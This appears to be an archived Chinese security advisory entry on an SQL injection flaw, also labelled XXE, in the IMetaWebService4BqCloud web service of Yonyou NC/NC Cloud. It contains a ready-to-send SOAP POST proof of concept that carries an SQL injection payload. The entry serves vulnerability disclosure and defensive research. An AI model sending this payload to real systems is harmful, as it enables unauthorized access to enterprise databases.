---
title: 关于NC及NC Cloud系统的IMetaWebService4BqCloud XXE的SQL注入漏洞的安全通告
cve: ''
severity: 高危
type: ''
vendor: 用友
product: NC NC Cloud
published: '2024-09-19'
poc: Public
language: http
source: https://security.yonyou.com/#/noticeInfo?id=323
biupoc_url: https://poc.biu.life/ti/9PvwLMJy9tIeDOtUzy6DlTPteV9wnQDsVqz700jpHjPi6sYNJBIbpObN1hndeDB71zJj8md1nWrX3c0m3kh6Lysqg2FDHtUkr7ZQrOQIvEqjSuJR7sSKXJB_h1ujC68J5jaqBUOdRU7oacTBDo0
references: []
---

# 关于NC及NC Cloud系统的IMetaWebService4BqCloud XXE的SQL注入漏洞的安全通告

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9PvwLMJy9tIeDOtUzy6DlTPteV9wnQDsVqz700jpHjPi6sYNJBIbpObN1hndeDB71zJj8md1nWrX3c0m3kh6Lysqg2FDHtUkr7ZQrOQIvEqjSuJR7sSKXJB_h1ujC68J5jaqBUOdRU7oacTBDo0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NC NC Cloud
- **收录日期**：2024-09-19
- **PoC 状态**：Public

## 描述

<span style="color: rgb(0, 0, 0);">NC及NC Cloud系统可利用webservice IMetaWebService4BqCloud XXE漏洞实现SQL注入。</span>

## PoC

```http
POST /uapws/service/uap.pubitf.ae.meta.IMetaWebService4BqCloud HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Length: 310
Content-Type: text/xml
Soapaction: urn:loadFields
User-Agent: Mozilla/5.0 (ZZ; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:imet="http://meta.ae.pubitf.uap/IMetaWebService4BqCloud"><soapenv:Header/><soapenv:Body><imet:loadFields><!--Optional:--><imet:string>SmartModel^2'+or+1%3d%3d1+--</imet:string></imet:loadFields></soapenv:Body></soapenv:Envelope>
```

独立文件：[`pocs/2024/2024_关于nc及nc-cloud系统的imetawebservice4bqcloud-xxe的sql注入漏洞的安全通告.http`](../../pocs/2024/2024_关于nc及nc-cloud系统的imetawebservice4bqcloud-xxe的sql注入漏洞的安全通告.http)


## 参考链接

- 来源：https://security.yonyou.com/#/noticeInfo?id=323
- 无
